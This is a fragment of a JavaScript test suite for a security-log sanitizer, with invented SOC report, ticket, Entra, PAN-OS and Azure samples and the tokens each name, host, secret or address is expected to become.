  { name: 'G8 a web application firewall\'s rule id is no host', input: 'ruleId: Microsoft_BotManagerRuleSet-1.0-UnknownBots-Bot100200', exact: true },
  { name: 'G9 a SIEM active list: the customer in its path, the creator\'s login, a string value', input: 'customer /All Customers/_SOC/Customer - EXAMPLE/EXAMPLE\nCreated By: jdoe-admin\nstringValue1 EXM_SVCWEBFARM',
    gone: ['EXAMPLE', 'jdoe-admin', 'EXM_SVCWEBFARM'], must: [/^customer \/All Customers\/_SOC\/Customer - (ORG_\d+)\/\1\nCreated By: USER_\d+\nstringValue1 HOST_\d+$/] },
  { name: 'G9n near misses: a person after "Created By:", a word after it, a plain string value', input: 'Created By: system\nModified By: automation\nstringValue2 Enabled',
    exact: true },
  { name: 'G10 coordinates with a double\'s decimals: each number one GEO token, the JSON whole', input: '{"latitude":53.349800109863281,"longitude":-6.260300159454346}',
    must: [/^\{"latitude":GEO_\d+,"longitude":GEO_\d+\}$/], mustNot: [/CARD_/] },
  { name: 'G10n near miss: a card number is still a card', input: 'card 4111 1111 1111 1111 exp 12/29', mustNot: [/4111/] },
  { name: 'G11 an account glued between the time and the process of an XDR timeline row', input: 'Nov 30th 2026 09:30:55jdoexbash.exe2934843340Process',
    gone: ['jdoex'], must: [/09:30:55 USER_\d+bash\.exe2934843340Process$/], restoreProbe: 'at 09:30:55 USER_01bash.exe', restoreExpect: 'at 09:30:55 jdoexbash.exe', restoreExact: true },
  // The independent review of 1.15.18.
  { name: 'G r3 near miss: a SIEM list\'s constants are no hosts', input: 'stringValue1 BRUTE_FORCE\nstringValue1 IOC_HASH_LIST\nstringValue1 TOR_EXIT\nstringValue1 CVE_2026_1234\nstringValue1 SEC_ALERT_HIGH\nstringValue1 MAX_RETRY_COUNT', exact: true },
  { name: 'G r4 "Created By" with a date after it, a bracket, two fields on a line, a copied grid, no colon; "Attached by" with another date format',
    input: 'Created By: jdoe-admin on 2026-01-05\nCreated By: jroe-admin (2026-01-05 10:12)\nCreated By: kdoe.adm, Modified By: svc_backup01\nCreated By\tldoe-admin\tModified By\tsvc_sync02\nCreated by mdoe-admin\nAttached by jexample On 05/01/2026 10:12\nAttached by kexample on 01-05-2026 10:12:00 AM',
    gone: ['jdoe-admin', 'jroe-admin', 'kdoe.adm', 'svc_backup01', 'ldoe-admin', 'svc_sync02', 'mdoe-admin', 'jexample', 'kexample'] },
  { name: 'G r4n near misses: words after "By", "Attached by mistake", a product', input: 'Updated By: auto-remediation\nCreated By: system\nAttached by mistake On 2026-01-05 10:12:00\nAttached by default on 2026-01-05\nCreated By: Microsoft-Windows-Security-Auditing\nModified By: Intune-MDM', exact: true },
  { name: 'G r4b the label in capitals', input: 'CREATED BY: jdoe-admin\nATTACHED BY jexample ON 2026-01-05 10:12:00', gone: ['jdoe-admin', 'jexample'] },
  { name: 'G r3b near miss: a list\'s names with a role word inside a longer word, a top-ten list; a server name is still a host', input: 'stringValue1 ATTACK_WEBSHELL\nstringValue1 ALERT_DB_DUMP\nstringValue1 MAL_APPDATA\nstringValue1 GEO_HOSTING\nstringValue1 FEED_ABUSECH2\nstringValue1 LIST_TOP10\nstringValue2 FAB_WEB01',
    keep: ['ATTACK_WEBSHELL', 'ALERT_DB_DUMP', 'MAL_APPDATA', 'GEO_HOSTING', 'FEED_ABUSECH2', 'LIST_TOP10'], gone: ['FAB_WEB01'] },
  { name: 'G r5 coordinates as JSON strings, in XML, after a space', input: '{"latitude":"53.349800109863281","longitude":"-6.260300159454346"}\n<latitude>53.349800109863281</latitude>\nlongitude -6.260300159454346',
    gone: ['53.3498', '6.2603'], mustNot: [/CARD_/] },
  { name: 'G r6 a card after a long number or an address is still a card', input: 'cards 4111111111111111.5555555555554444\nRef 20261130.4111111111111111\n10.1.2.3.4111111111111111', mustNot: [/4111111111111111/, /5555555555554444/] },
];
// The SOC audit's gap list of 29 Nov 2026 (1.15.19, the list GAPS_1129: "H" and the brief's item, "n" a near miss, "guard" a shape that
// already passes, "r" the independent review). Every value is invented.
const GAPS_1129 = [
  { name: 'H1 the customer in a report\'s title, its PDF\'s name and the requester line: one ORG token; another customer stays its own',
    input: 'Subject: Cortex XDR Report - ACME - Failed Login and Locked out Daily Report\nAttachment: ACME - Failed Login and Locked out Daily Report_1234567890.pdf\nRequester: ACME - OPS - itdepartment\nOther customer: Fabrikam Ltd',
    gone: ['ACME', 'Fabrikam'], must: [/^Subject: Cortex XDR Report - (ORG_\d+) - Failed Login and Locked out Daily Report\nAttachment: \1 - Failed Login/, /Requester: (ORG_\d+) - OPS - /], keep: ['Failed Login and Locked out Daily Report_1234567890.pdf'] },
  { name: 'H2 the customer in an XSIAM report\'s title, the tenant line and the greeting is ORG, never USER',
    input: 'Cortex XSIAM Report - Northwind - Daily Failed Logins\nTenant: Northwind\nHello Northwind team,', gone: ['Northwind'], mustNot: [/USER_/], must: [/^Cortex XSIAM Report - (ORG_\d+) - Daily Failed Logins\nTenant: \1\nHello \1 team,$/] },
  { name: 'H1n near miss: a report title with a word between the dashes', input: 'Cortex XDR Report - Daily - Failed logins', exact: true },
  { name: 'H3 a one-time code in a report\'s download link: the whole value one token', input: 'Download: https://reports.contoso-reports.example/dl?id=7&otp=a1b2c3d4e5f6a7b8&x=1',
    gone: ['a1b2c3d4e5f6a7b8'], must: [/&otp=SECRET_\d+&x=1$/] },
  { name: 'H4 guard: a host column of a daily failed-login report', input: 'Host,Failed,User\nwebsrv-portal01,12,jdoe', gone: ['websrv-portal01', 'jdoe'] },
  { name: 'H5 a sender in capitals at the end of a forwarded subject (a placeholder name such as "JANE EXAMPLE DOE" is no name, as before)',
    input: 'Ticket: Fwd: Receipt 1234 from JANE MARIE LEVINSON', gone: ['JANE', 'MARIE', 'LEVINSON'], keep: ['Receipt 1234 from '] },
  { name: 'H5n near miss: words in capitals after "from"', input: 'Report from SOC TEAM\nAlert from MICROSOFT DEFENDER', exact: true },
  { name: 'H6 guard: the summary macro label "Source location / IP" stays', input: 'Source location / IP: 203.0.113.9', keep: ['Source location / IP: '] },
  { name: 'H7 the "Connector Server" of a device-not-reporting log is a host', input: 'Device not reporting\nConnector Server: colsrv0099.corp.example',
    gone: ['colsrv0099', 'corp'], must: [/Connector Server: HOST_\d+\.DOMAIN_\d+$/] },
  { name: 'H8 a server with a capital after its number, and a file server, in a close note', input: 'Logged in on ABSRV0001X over SSH, then copied between shares on FS-EXAMPLE02.',
    gone: ['ABSRV0001X', 'FS-EXAMPLE02'] },
  { name: 'H8n near misses: an update id, a short name, small letters', input: 'Installed KB5034441A on WIN10X; file abcd0123x', exact: true },
  // The independent review of 1.15.19.
  { name: 'H r1 near misses: a constant, a model, an error code or a unit with a capital after it is no host', input: 'Patch KB12345A and MS17010E. Error code ERR404B. HP DL380G servers, chip ATMEGA328P, switch WS2960X, budget USD100K, firmware FW2023B.', exact: true },
  { name: 'H r2 near misses: a report\'s own word between the dashes is no customer', input: 'SOC Report - Firewall - Weekly\nThe firewall blocked 4 hosts.\nMDR Report - Executive - Q3\nMicrosoft Sentinel Report - Summary - Daily\nSOC Report - Overview - Weekly', exact: true },
  { name: 'H r3 the title with an em dash, without spaces, after a tag, of another product, "Scheduled Report"',
    input: 'Cortex XDR Report — ACME — Failed Login Daily Report\nCortex XDR Report-GLOBEX-Failed Login\nFwd: [EXTERNAL] Cortex XSOAR Report - INITECH - Playbook Failures\nCortex XDR Scheduled Report - VANDELAY - Logins\nACME, GLOBEX, INITECH and VANDELAY',
    gone: ['ACME', 'GLOBEX', 'INITECH', 'VANDELAY'] },
  { name: 'H r4 near miss: a word after "Connector Server:" or "Collector Server:" stays', input: 'Collector Server: Not configured\nConnector Server: Primary', exact: true },
  { name: 'H r5 near miss: a plural word in capitals after "from" is no surname', input: 'Warning from MAX RETRIES', exact: true },
  { name: 'H r6 the customer stays a token when the paste also writes it in an address, a link, a path or a host name',
    input: 'To: itdepartment@acme.example\nSubject: Cortex XDR Report - ACME - Failed Login and Locked out Daily Report\nRequester: ACME - OPS - itdepartment\nCortex XSIAM Report - Northwind - Weekly Alerts Summary\nHello Northwind team,\nView: https://northwind.xdr.eu.example.com/reports/1\nSaved as /exports/northwind/daily.pdf\nacme-fw01 is fine.',
    gone: ['ACME - ', 'Northwind'] },
  { name: 'H r6n near misses: a product or a file system between the dashes or before the number', input: 'SOC Report - Sophos - Weekly\nSophos agents updated\nSOC Report - Patching - Weekly\nNTFS300A and HDFS200X', exact: true },
];
// The Zendesk SOC Suite's brief of 28 Nov 2026 on a ticket page copied whole (1.15.20, the list PAGE_1128: "P" and the brief's item, "n" a
// near miss, "guard" a shape that already passes, "r" the independent review). Every value is invented.
const PAGE_1128 = [
  { name: 'P1 guard (Naor\'s decision of 24 Nov 2026): a Zendesk ticket number stays readable in the tab bar and the header',
    input: 'Malicious Browser Extension\n#123457\nPending Incident #123458\nTicket: #123456', exact: true },
  { name: 'P2 a tab title\'s subgroup in lower_snake case is ORG and its alert id ID_REF', input: 'acme_widgets_eu | Malicious Browser Extension - 160385681\n#123457\nPending Incident #123458',
    gone: ['acme_widgets_eu', '160385681'], must: [/^ORG_\d+ \| Malicious Browser Extension - ID_REF_\d+\n#123457\n/] },
  { name: 'P2n near miss: a field in lower_snake case before a bar stays', input: 'source_ip | 203.0.113.9 - 443', keep: ['source_ip | '] },
  { name: 'P3 guard: a project manager\'s name in a tag; other tags stay', input: 'Tags\npm_dana_levi\nsend_3a\nfrom_xsiam\nsource_ip',
    gone: ['dana', 'levi'], keep: ['\nsend_3a\nfrom_xsiam\nsource_ip'] },
  { name: 'P4 the organization glued after the site in the requester line: one token, with a space so Restore reads it',
    input: 'Requester\nACME_ItalyACME Dana Levi - IT Infrastructure', gone: ['ACME', 'Dana', 'Levi'], must: [/^Requester\n(ORG_\d+)_Italy \1 NAME_\d+ - IT Infrastructure$/],
    restoreProbe: 'ORG_01_Italy ORG_01', restoreExpect: 'ACME_Italy ACME', restoreExact: true },
  { name: 'P4b an organization of the case in capitals glued after a word', input: 'Customer: GLOBEX\nTicket from ItalyGLOBEX today', gone: ['GLOBEX'], must: [/Italy (ORG_\d+) today$/] },
  { name: 'P4n near misses: capitals glued after a word that are no organization of the case', input: 'Customer: GLOBEX\nOpened in macOS and iPhoneSE', keep: ['macOS', 'iPhoneSE'] },
  { name: 'P5 the team\'s own address in a signature is one token with External domains off; an alert\'s sender keeps its domain', opts: { optExtDomain: false },
    input: 'Best regards,\nSOC Team\nEmail: soc-shared@acmesoc.example\nSender: x@phish-example.example', gone: ['soc-shared', 'acmesoc'], keep: ['@phish-example.example'] },
  { name: 'P5n near miss: an Email line with no sign-off above it keeps the external domain', opts: { optExtDomain: false },
    input: 'Alert fields\nEmail: x@phish-example.example', keep: ['@phish-example.example'] },
  // The independent review of 1.15.20.
  { name: 'P r1 near misses: a lure\'s own sign-off, a webmail signature, "Best practice" before an Email line keep the domain readable', opts: { optExtDomain: false },
    input: 'Regards,\nMicrosoft Account Team\nEmail: no-reply@micros0ft-support.example\nSender domain: micros0ft-support.example\nThanks,\nDana Levi\nEmail: dana.levi@gmail.com\nBest practice is to block it.\nEmail: attacker@bad-sender.example', // allow-real-looking (a made-up webmail address: the point of the case)
    keep: ['@micros0ft-support.example', 'Sender domain: micros0ft-support.example', '@gmail.com', '@bad-sender.example'] },
  { name: 'P r2 near misses: a key in lower_snake case before a bar outside a ticket page, or with a date', input: 'error_code | Connection reset by peer - 10054321\n{"error_code": 104}\nbuild_number | nightly release - 20261130', exact: true },
  { name: 'P r3 near misses: an organization glued inside a link, a path, a host or a blob stays as written', input: 'Organization: ACME\nhttps://portalACME.example.com/x\nC:\\Users\\dlevi\\exportACME.csv\ncaseACME-77 wsACME', mustNot: [/ ORG_\d+[.\-]/, /portal ORG/, /export ORG/] },
  { name: 'P r4 near misses: capitals before and after a word in code', input: 'const MAX_ValueMAX = 5\nISO_StandardISO', exact: true },
  { name: 'P r5 a subgroup of the organization the page names keeps one org token (R7 form)', input: 'Organization: ACME\nacme_widgets_eu | Malicious Browser Extension - 160385681\n#123457\nTags\npm_acme_widgets_eu',
    gone: ['acme'], must: [/^Organization: (ORG_\d+)\n\1_widgets_eu \| /] },
  { name: 'P r6 near miss: log rows pasted in a comment of a ticket page', input: '#123457\nPending Incident #123458\nCustomer pasted:\nbuild_number | Nightly release build - 20261130\nerror_code | Connection reset by peer - 10054321\n{"error_code": 104}', exact: true },
  { name: 'P r7 near miss: a lure that signs as a security team keeps its domain readable', opts: { optExtDomain: false },
    input: 'Your mailbox is locked. Unlock: hxxps://m365-unlock.example/a\nBest regards,\nMicrosoft Security Operations\nEmail: alerts@m365-unlock.example\n---\nIOC: m365-unlock.example', keep: ['@m365-unlock.example', 'IOC: m365-unlock.example'] },
  { name: 'P r8 the glued organization before a full stop, a colon or a quote', input: 'Customer: GLOBEX\nSee ItalyGLOBEX. Then "ItalyGLOBEX": ok', gone: ['GLOBEX'] },
];
// The SOC audit's gap list of 1 Dec 2026 (1.15.22, the list GAPS_1201: "A" and the brief's row, "n" a near miss, "guard" a shape that
// already passes, "r" the independent review). Every value is invented.
const GAPS_1201 = [
  { name: 'A1 guard: a Cortex "Source Host Name" with its agent type is the host, the same token as Host Name',
    input: 'Source Host Name LAB-JSMITH-LP · AGENT_TYPE_WORKSTATION\nHost Name LAB-JSMITH-LP', gone: ['JSMITH'], must: [/^Source Host Name (HOST_\d+) · AGENT_TYPE_WORKSTATION\nHost Name \1$/] },
  { name: 'A1b guard: "Source Host Name:" alone, small letters, tab-separated', input: 'Source Host Name: lab-jdoe-lp · AGENT_TYPE_WORKSTATION\nSource Host Name\tLAB-KDOE-LP',
    gone: ['jdoe', 'KDOE'], keep: [' · AGENT_TYPE_WORKSTATION'] },
  { name: 'A2 guard: folders that start with r or n after a backslash stay whole in a command line',
    input: 'Command Line: "C:\\apps\\Tool-2.0\\runtime\\node.exe" C:\\apps\\new\\run.js\nInitiator CMD\t"C:\\apps\\Tool-2.0\\runtime\\node.exe" C:\\apps\\Tool-2.0\\resources\\run.js', exact: true },
  { name: 'A2b guard: the same path in a paste whose line breaks are escaped', input: 'Process: C:\\apps\\Tool-2.0\\runtime\\node.exe\\nParent: C:\\Windows\\explorer.exe\\nUser: jdoe',
    keep: ['C:\\apps\\Tool-2.0\\runtime\\node.exe\\nParent: C:\\Windows\\explorer.exe\\nUser: '], gone: ['jdoe'] },
  { name: 'A3 a description in Hebrew with a note in brackets is one token, its closing bracket inside it', input: 'Description: חשבון שירות (Backup)\nDepartment: IT',
    must: [/^Description: DESC_\d+\nDepartment: IT$/], roundTrip: true },
  { name: 'A3n guard: an English description stays readable, bracket and all', input: '[Source user]\nDescription: Service account (Backup)', exact: true },
  { name: 'A4 guard: a closing reason in the history stays readable', input: '=== ALERT ===\nCustomer: Northwind\n=== HISTORY ===\n#123456 · 2026-11-29 · Solved · Customer Notified - False Positive\n- Closing reason: Customer Notified - False Positive',
    keep: ['Customer Notified - False Positive\n- Closing reason: Customer Notified - False Positive'], mustNot: [/Notified - ORG_/] },
  { name: 'A5 guard: a results header row keeps its column names', input: '=== RESULTS ===\nruns | host | process\n3 | ws-example01 | cmd.exe\n=== RESULTS ===\nruns\thost\tprocess\n4\tws-example02\tpwsh.exe',
    keep: ['=== RESULTS ===\nruns | host | process\n3 | HOST_', '=== RESULTS ===\nruns\thost\tprocess\n4\tHOST_'] },
  { name: 'A6 a well-known vendor after the new "Signature vendor" label stays; any other company there stays ORG (row 6 waits for Naor)',
    input: 'Customer: Northwind\nSignature vendor: Microsoft Corporation\nSigner vendor: Example Software GmbH', keep: ['Signature vendor: Microsoft Corporation'], gone: ['Northwind', 'Example Software'] },
  { name: 'A6c guard: a link of a malicious-file alert stays readable with External domains off', opts: { optExtDomain: false },
    input: 'Malicious file detected\nFile URL: http://bad-invoice.example.net/invoice.zip\nDomain: bad-invoice.example.net', exact: true },
  { name: 'A7 guard: a person\'s name in pm_ tags, inline and one per line', input: 'Tags: from_xsiam pm_dana_levi send_3a\nTags\npm_noa_cohen\nsend_3a',
    gone: ['dana', 'levi', 'noa', 'cohen'], keep: ['from_xsiam pm_NAME_', '\nsend_3a'] },
  { name: 'A8 the customer written with and without a business word in one bundle: one ORG token', input: '=== ALERT ===\nCustomer: Northwind Traders\n=== HISTORY ===\ncustomer: Northwind',
    gone: ['Northwind'], must: [/^=== ALERT ===\nCustomer: (ORG_\d+) Traders\n=== HISTORY ===\ncustomer: \1$/], roundTrip: true },
  { name: 'A8b the short spelling first', input: 'Customer: Northwind\nCompany: Northwind Traders', gone: ['Northwind'], must: [/^Customer: (ORG_\d+)\nCompany: \1 Traders$/], roundTrip: true },
  { name: 'A8n near miss: two customers that share no first word keep two tokens', input: 'Customer: Northwind Traders\nCustomer: Fabrikam', check: o => { const t = o.match(/ORG_\d+/g) || []; return t.length === 2 && t[0] !== t[1] ? '' : 'tokens ' + t.join(' '); } },
  { name: 'A9 an Entra sign-in\'s RequestType stays; employee id and immutable id are ID_REF tokens, the street address ADDRESS; the token id stays',
    input: '{"RequestType": "Login:Login", "UniqueTokenIdentifier": "aBcDeFgHiJkLmNoPqRsT12", "OnPremisesImmutableId": "AbCdEfGhIjKlMnOpQrStUv==", "EmployeeId": "E1234567", "StreetAddress": "12 Example Street"}',
    gone: ['E1234567', 'AbCdEfGhIjKlMnOpQrStUv', '12 Example Street'], keep: ['"RequestType": "Login:Login"', '"UniqueTokenIdentifier": "aBcDeFgHiJkLmNoPqRsT12"'],
    must: [/"OnPremisesImmutableId": "ID_REF_\d+", "EmployeeId": "ID_REF_\d+", "StreetAddress": "ADDRESS_\d+"\}$/], roundTrip: true },
  { name: 'A9b the same attributes as labels', input: 'RequestType: Login:Login\nEmployee ID E1234567\nEmployee ID: E7654321\nImmutable ID: QWJjZGVmZ2hpamtsbW5vcA==\nStreet Address: 12 Example Street',
    gone: ['E1234567', 'E7654321', 'QWJjZGVmZ2hpamtsbW5vcA', 'Example Street'], keep: ['RequestType: Login:Login\nEmployee ID ID_REF_', 'Street Address: ADDRESS_'] },
  { name: 'A9n near misses: an employee id that is a word or empty, a prose mention', input: 'Employee ID: none\nEmployee ID: N/A\nThe employee ID was missing.\nRequestType: Login:Login', exact: true },
  { name: 'A10 a VPN gateway\'s Vserver and NatIP outside RFC 1918 are the customer\'s IP_EXT; another public address stays',
    input: 'Vserver 198.51.100.5:443 NatIP 198.51.100.6 ClientIP 203.0.113.9\nVserver: 198.51.100.5:443', gone: ['198.51.100.5', '198.51.100.6'], keep: ['ClientIP 203.0.113.9'],
    must: [/^Vserver (IP_EXT_\d+):443 NatIP IP_EXT_\d+ ClientIP 203\.0\.113\.9\nVserver: \1:443$/] },
  { name: 'A10n near miss: a public IP under another label stays', input: 'Source IP 198.51.100.7\nServer 198.51.100.8', exact: true },
  { name: 'A11 the suite\'s RAW marker on a line of its own before a bundle heading inside a paste is dropped; an earlier copy\'s header stays (as since 1.14.2)',
    input: 'Results copy\n=== RAW BUNDLE: paste into the Data Sanitizer first ===\n=== ALERT ===\nHost: ws-a01\n----- SANITIZED LOGS (Data Sanitizer 1.15.21) -----\nHost: HOST_01',
    mustNot: [/RAW BUNDLE/], must: [/^Results copy\n=== ALERT ===\nHost: HOST_\d+\n----- SANITIZED LOGS \(Data Sanitizer 1\.15\.21\) -----\nHost: HOST_01$/] },
  { name: 'A11n near miss: the marker quoted in a sentence stays', input: 'The suite writes "=== RAW BUNDLE: paste into the Data Sanitizer first ===" first.', exact: true },
  { name: 'A12 guard: the short name and the FQDN of one agent share one host token in either order', input: 'Host Name ws-example01.corp.example.local\nSource Host Name WS-EXAMPLE01\nSource Host Name WS-EXAMPLE02\nHost Name ws-example02.corp.example.local',
    check: o => { const m = o.match(/HOST_\d+/g) || []; return m.length === 4 && m[0] === m[1] && m[2] === m[3] && m[0] !== m[2] ? '' : 'hosts ' + m.join(' '); } },
  // The independent review of 1.15.22.
  { name: 'A r1 Entra\'s RequestType inside JSON stays, and the JSON stays whole', input: '{"RequestType": "Login:Login", "EmployeeId": "E1234567"}\n{"AuthenticationDetails":[{"RequestType":"Login:Login","x":1}],"UniqueTokenIdentifier":"aBcDeFgHiJkLmNoPqRsT12"}',
    must: [/^\{"RequestType": "Login:Login", "EmployeeId": "ID_REF_\d+"\}\n\{"AuthenticationDetails":\[\{"RequestType":"Login:Login","x":1\}\],"UniqueTokenIdentifier":"aBcDeFgHiJkLmNoPqRsT12"\}$/] },
  { name: 'A r2 a signer stays ORG under initials, another spelling, a person\'s name or a surname of the customer (the reason row 6 waits)',
    input: 'Customer: Coho Winery\nSigner: CW Labs Ltd\nCustomer: Northwind\nSigner: NW Corp\nSigner: Northwinds Ltd\nSigner: Dana Levi Ltd\nSigner: Shapiro Brothers Ltd',
    gone: ['CW Labs', 'NW Corp', 'Northwinds', 'Dana Levi', 'Shapiro'] },
  { name: 'A r3 two spellings in other letter cases, or two longer names on one short one, or more than one word after it: no fold, Restore exact',
    input: 'Customer: Northwind Traders\ncustomer: northwind\nCustomer: Litware\nCustomer: Litware Traders\nCustomer: Litware Health\nCustomer: Fabrikam\nCompany: Fabrikam Traders Europe West', roundTrip: true,
    gone: ['Northwind', 'northwind', 'Litware', 'Fabrikam', 'Europe West'] },
  { name: 'A r4 the folded spelling in a later paste of the case keeps the short name\'s token', pre: ['Customer: Northwind Traders\ncustomer: Northwind'], input: 'Customer: Northwind Traders Ltd',
    must: [/^Customer: ORG_01 Traders Ltd$/] },
  { name: 'A r6 a department in Hebrew with a bracket note, a description with square brackets', input: 'Department: מחלקת מערכות (IT)\nDescription: חשבון שירות [Backup]', must: [/^Department: DEPT_\d+\nDescription: DESC_\d+$/], roundTrip: true },
  { name: 'A r7 a street address up to its closing quote or the end of the line; a date after an employee id label stays', input: '{"streetAddress": "12 Example Street, Apt 4"}\nStreet Address: 12 Example Street, Springfield\nemployee id: 2024-11-30',
    gone: ['Apt 4', 'Springfield', 'Example Street'], keep: ['employee id: 2024-11-30'], roundTrip: true },
];
// The SOC audit's afternoon gap list of 30 Nov 2026 (1.15.23, the list AFT_1130: "F" and the brief's row letter, "n" a near miss, "guard"
// a shape that already passes, "r" the independent review). Every value is invented.
const AFT_1130 = [
  { name: 'Fa guard: PAN-OS zones and App-IDs stay readable in a tab table, a CSV, key=value and a markdown table',
    input: 'receive_time\tfrom_zone\tto_zone\tapp\n2026/11/30 10:00:00\tDC_Servers\tON_DMZ\tsnmp-trap\nfrom_zone=DC_Servers to_zone=ON_DMZ app=snmp-trap\n| from_zone | to_zone | app |\n|---|---|---|\n| Trust_LAN | Untrust | web-browsing |\nvsys1,DC_Servers,ON_DMZ,snmp-trap', exact: true },
  { name: 'Fb an Identity Protection risk property list is no account', input: 'Unfamiliar sign-in properties\nThe following properties of this sign-in are unfamiliar for the given user: ASN, Browser, IP, Location',
    exact: true },
  { name: 'Fb2 "Multi-stage" of an incident title is no account, also after a User label', input: 'Multi-stage incident involving Initial access & Lateral movement on multiple endpoints\nUser: Multi-stage\nIncident name: Multi-stage incident involving Execution',
    mustNot: [/USER_/], keep: ['Multi-stage incident involving Initial access'] },
  { name: 'Fbn near miss: an account after "the given user:" in a sentence is still an account', input: 'The sign-in of the given user: jdoe was blocked', gone: ['jdoe'] },
  { name: 'Fc an ELK JSON label key is no secret; base64 agent and asset ids stay whole', input: '{"_source": {"deviceCustomNumber2Label": "Alert Count", "deviceCustomNumber2": 5, "deviceCustomString1Label": "Rule Name", "agentId": "3kQx9ZPIBABCd7==", "deviceAssetId": "AbCdEf123GhIj==", "deviceZoneName": "Internal_Servers"}}',
    exact: true },
  { name: 'Fcn near miss: a random secret as a JSON value is still a secret', input: '{"apiKey": "Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a"}', gone: ['Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a'] },
  { name: 'Fd people in an email-security incident list: Sender, Recipient and First reporter columns', input: 'Sender\tRecipient\tFirst reporter\nJordan Levinson\tPriya Sharma\tAlex Morgan',
    gone: ['Jordan', 'Levinson', 'Priya', 'Sharma', 'Alex', 'Morgan'], keep: ['Sender\tRecipient\tFirst reporter\nNAME_'] },
  { name: 'Fd2 a first name beside a surname the case already holds joins the person', pre: ['Recipient: Priya Sharma'], input: 'Sender\tRecipient\nJordan Levinson\tPriya Sharma', gone: ['Priya', 'Sharma', 'Jordan', 'Levinson'] },
  { name: 'Fdn near miss: a mail address in the Sender column stays one USER', input: 'Sender\tSubject\njroe@phish-example.example\tInvoice due', gone: ['jroe'], mustNot: [/NAME_/] },
  { name: 'Fe a Relationship Assessment line: the job title TITLE, the department and division DEPT', input: 'Relationship Assessment\nSenior Analyst, Regional Pricing, Retail Ops EMEA\nInteractions: 12',
    gone: ['Senior Analyst', 'Regional Pricing', 'Retail Ops'], must: [/^Relationship Assessment\nTITLE_\d+, DEPT_\d+, DEPT_\d+\nInteractions: 12$/], roundTrip: true },
  { name: 'Fen near miss: a comma list elsewhere stays', input: 'Status\nOpen, Pending, Closed\nSenior Analyst, Regional Pricing, Retail Ops EMEA', exact: true },
  { name: 'Ff guard: a click-tracking link\'s base64 path stays whole', input: 'url,verdict\nhttps://click.example.test/QWxwaGFCZXRh,clean\n"https://click.example.test/c/QWxwaGFCZXRhR2FtbWE=/x",clean',
    mustNot: [/HOST_/, /QWxwaGE_/] },
  { name: 'Fg the customer inside a resource group name: the resource group is one CLOUD token in the link and in the RELATED field',
    input: 'https://portal.azure.com/#@tenant.example/resource/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/mssp_sentinel_examplecorp/providers/Microsoft.OperationalInsights/workspaces/law-examplecorp\nresource group: mssp_sentinel_examplecorp',
    gone: ['examplecorp'], must: [/resourceGroups\/(CLOUD_\d+)\/providers\/.*\nresource group: \1$/] },
  { name: 'Fh Azure resource names in an AzureActivity Resources column: resource groups, storage accounts and Service Bus queues one CLOUD token each, consistent',
    input: '/subscriptions/11111111-2222-3333-4444-555555555555/resourcegroups/rgexample/providers/Microsoft.Storage/storageAccounts/stexampledata01\n/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/RGEXAMPLE/providers/Microsoft.ServiceBus/namespaces/sbexample/queues/ordersqueuedev\n/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rgexample/providers/Microsoft.ServiceBus/namespaces/sbexample/queues/invoicesqueue\nStorage account: stexampledata01',
    gone: ['rgexample', 'stexampledata01', 'sbexample', 'ordersqueuedev', 'invoicesqueue'], mustNot: [/HOST_/],
    // RGEXAMPLE and rgexample are one resource group (Azure ignores the letter case): one token, which restores as the first spelling.
    check: o => { const rg = o.match(/resourcegroups\/(CLOUD_\d+)/gi) || []; return new Set(rg.map(x => x.split('/')[1])).size === 1 && rg.length === 3 ? '' : 'resource groups ' + rg.join(' '); } },
  { name: 'Fhn near miss: the provider and type words of an ARM path stay', input: '/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg1/providers/Microsoft.ServiceBus/namespaces/sb1/queues/q1',
    keep: ['/providers/Microsoft.ServiceBus/namespaces/', '/queues/'] },
  { name: 'Fi guard: MAC-style colon hex in Contributing Events rows: one MAC token each, the rows kept', input: 'Contributing Events\nTimestamp\tEvent\tMAC\tProcess\n2026-11-30 10:00\tProcessStart\t0a:97:44:4d:df:3e\tcmd.exe\n2026-11-30 10:01\tProcessStart\t0a:97:44:4d:df:3f\tcmd.exe',
    mustNot: [/HOST_/], must: [/\tProcessStart\tMAC_\d+\tcmd\.exe\n2026-11-30 10:01\tProcessStart\tMAC_\d+\tcmd\.exe$/] },
  { name: 'Fj a host glued to the suite\'s "Recovered host context" label: the label stays whole, the host is its token', input: '=== ALERT ===\nRecovered host contextEXSRV01 · AGENT_TYPE_SERVER\nHost: EXSRV01',
    gone: ['EXSRV01'], must: [/^=== ALERT ===\nRecovered host context ?(HOST_\d+) · AGENT_TYPE_SERVER\nHost: \1$/], restoreProbe: 'Recovered host context HOST_01 · x', restoreExpect: 'Recovered host context EXSRV01 · x', restoreExact: true },
  // The independent review of 1.15.23.
  { name: 'F r1 near misses: everyday words and Azure system names of an ARM path are not learned, so prose keeps them',
    input: '/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/production/providers/Microsoft.ServiceBus/namespaces/sbexample01/queues/orders\nThe orders queue had 5 orders pending in production.\n/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sql-01/providers/Microsoft.Sql/servers/sqlexample01/databases/master',
    keep: ['/queues/orders\nThe orders queue had 5 orders pending in production.', '/databases/master'], gone: ['sbexample01', 'rg-sql-01', 'sqlexample01'] },
  { name: 'F r2 a random key of a JSON map is still a secret', input: '{"apiKeys": {"Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a": "prod", "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY": 1}}', gone: ['Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a', 'aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY'] },
  { name: 'F r3 storage and Cosmos DB children: containers, shares, tables, queues and the account', input: '/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-data-01/providers/Microsoft.Storage/storageAccounts/stexample02/blobServices/default/containers/invoices-2026\n/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-data-01/providers/Microsoft.Storage/storageAccounts/stexample02/fileServices/default/shares/hrshare01\n/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-data-01/providers/Microsoft.DocumentDB/databaseAccounts/cosmosexample01/sqlDatabases/custdb01/containers/orders01',
    gone: ['invoices-2026', 'hrshare01', 'cosmosexample01', 'custdb01', 'orders01', 'stexample02'], keep: ['/blobServices/default/containers/', '/fileServices/default/shares/'] },
